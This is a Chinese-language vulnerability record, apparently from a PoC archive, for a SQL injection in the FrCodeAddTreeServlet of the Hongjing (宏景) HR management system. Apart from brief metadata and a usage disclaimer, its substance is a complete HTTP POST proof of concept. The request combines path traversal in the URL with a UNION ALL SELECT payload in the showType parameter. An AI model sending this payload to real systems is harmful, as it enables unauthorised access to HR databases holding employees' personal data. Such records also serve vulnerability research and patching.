---
title: 宏景人力资源管理系统 FrCodeAddTreeServlet SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 宏景
product: 宏景人力资源管理系统
published: '2024-03-28'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/a0dca9bf-2c2c-4b87-ab47-a354891d5e90
biupoc_url: https://poc.biu.life/ti/JKZ8fJF4D1OmrSMfQvbvVG1IxWVlzhQ8Cc06BbYA_pYrCkKBCTOWtRUN7R9kFzHFSUoCOg4ECsIEWQ0Iwx22PTQuZKWyB_VItc0TPnmnDRkDR9i3c-2I0HY1jHwESw
references: []
---

# 宏景人力资源管理系统 FrCodeAddTreeServlet SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JKZ8fJF4D1OmrSMfQvbvVG1IxWVlzhQ8Cc06BbYA_pYrCkKBCTOWtRUN7R9kFzHFSUoCOg4ECsIEWQ0Iwx22PTQuZKWyB_VItc0TPnmnDRkDR9i3c-2I0HY1jHwESw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：宏景人力资源管理系统
- **收录日期**：2024-03-28
- **PoC 状态**：Public

## 描述

宏景人力资源管理系统 FrCodeAddTreeServlet 存在SQL注入漏洞

## PoC

```http
POST /templates/attestation/../../servlet/FrCodeAddTreeServlet HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

params=&issuperuser=&parentid=&privType=&manageprive=&action=&target=&showType=1'+UNION+ALL+SELECT+123,NULL,NULL,NULL,NULL,NULL--+
```

独立文件：[`pocs/2024/2024_宏景人力资源管理系统-frcodeaddtreeservlet-sql注入漏洞.http`](../../pocs/2024/2024_宏景人力资源管理系统-frcodeaddtreeservlet-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/a0dca9bf-2c2c-4b87-ab47-a354891d5e90
- 无
